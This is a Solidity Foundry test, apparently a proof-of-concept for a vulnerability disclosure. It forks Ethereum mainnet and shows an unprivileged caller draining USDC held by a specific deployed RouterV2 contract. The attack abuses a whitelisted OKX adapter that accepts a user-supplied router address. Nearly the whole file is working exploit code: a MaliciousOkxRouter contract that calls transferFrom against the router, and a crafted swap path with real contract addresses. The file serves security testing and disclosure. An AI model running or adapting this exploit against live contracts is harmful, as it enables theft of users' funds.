// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Test.sol";

interface IERC20Like {
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

struct SwapUnit {
    address adapter;
    address tokenIn;
    address tokenOut;
    bytes swapData;
}

struct SwapPath {
    uint256 inputAmount;
    address recipient;
    bool useBalanceOnchain;
    SwapUnit[] units;
}

interface IRouterV2Like {
    function swapTokens(SwapPath[] memory paths) external returns (uint256[] memory);
}

contract MaliciousOkxRouter {
    function unxswapByOrderId(uint256, uint256 amount, uint256, bytes32[] calldata) external returns (uint256) {
        // Pull approved token from router context (msg.sender is RouterV2 proxy under delegatecall).
        IERC20Like(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48).transferFrom(msg.sender, tx.origin, amount);
        return 0;
    }

    function execute(address token, address to, uint256 amount) external returns (uint256) {
        IERC20Like(token).transferFrom(msg.sender, to, amount);
        return 0;
    }
}

contract C401_RouterAdapter is Test {
    string internal constant RPC_URL = "https://rpc.mevblocker.io";
    uint256 internal constant FORK_BLOCK = 25_730_000;

    address internal constant ROUTER_V2 = 0x324596C1682a5675008f6e58F9C4E0A894b079c7;
    address internal constant OKX_ADAPTER = 0x8fE56ef6fD4f64dd2A0eB21FB634391890455f63;
    address internal constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address internal constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;

    address internal victim = makeAddr("victim");
    address internal attacker = makeAddr("attacker");

    function test_C401_unprivilegedCanUseOkxAdapterDataToDrainRouterHeldUSDC() external {
        vm.createSelectFork(RPC_URL, FORK_BLOCK);

        // Victim funds become router-held balance (e.g. accidental transfer / stranded funds).
        uint256 victimLoss = 500_000e6; // 500k USDC
        deal(USDC, victim, victimLoss);
        vm.prank(victim);
        IERC20Like(USDC).transfer(ROUTER_V2, victimLoss);
        assertEq(IERC20Like(USDC).balanceOf(ROUTER_V2), victimLoss, "router must hold victim funds");

        // Attacker builds swap path using a production-whitelisted adapter.
        // Critical mismatch: okx adapter accepts user-supplied router + approve target.
        MaliciousOkxRouter sink = new MaliciousOkxRouter();
        bytes32[] memory pools = new bytes32[](0);
        bytes memory data =
            abi.encodeWithSelector(MaliciousOkxRouter.unxswapByOrderId.selector, uint256(1), uint256(1), uint256(0), pools);
        bytes memory okxSwapData = abi.encode(address(sink), address(sink), data);

        SwapUnit[] memory units = new SwapUnit[](1);
        // tokenOut intentionally differs from tokenIn so router does not skip the unit.
        units[0] = SwapUnit({adapter: OKX_ADAPTER, tokenIn: USDC, tokenOut: USDT, swapData: okxSwapData});

        SwapPath[] memory paths = new SwapPath[](1);
        paths[0] = SwapPath({inputAmount: 0, recipient: attacker, useBalanceOnchain: true, units: units});

        uint256 attackerBefore = IERC20Like(USDC).balanceOf(attacker);
        vm.prank(attacker, attacker);
        IRouterV2Like(ROUTER_V2).swapTokens(paths);
        uint256 attackerAfter = IERC20Like(USDC).balanceOf(attacker);

        // Economic consequence: attacker receives victim's router-held USDC.
        assertEq(attackerAfter - attackerBefore, victimLoss, "attacker did not receive stolen USDC");
        assertEq(IERC20Like(USDC).balanceOf(ROUTER_V2), 0, "router USDC not drained");
    }
}

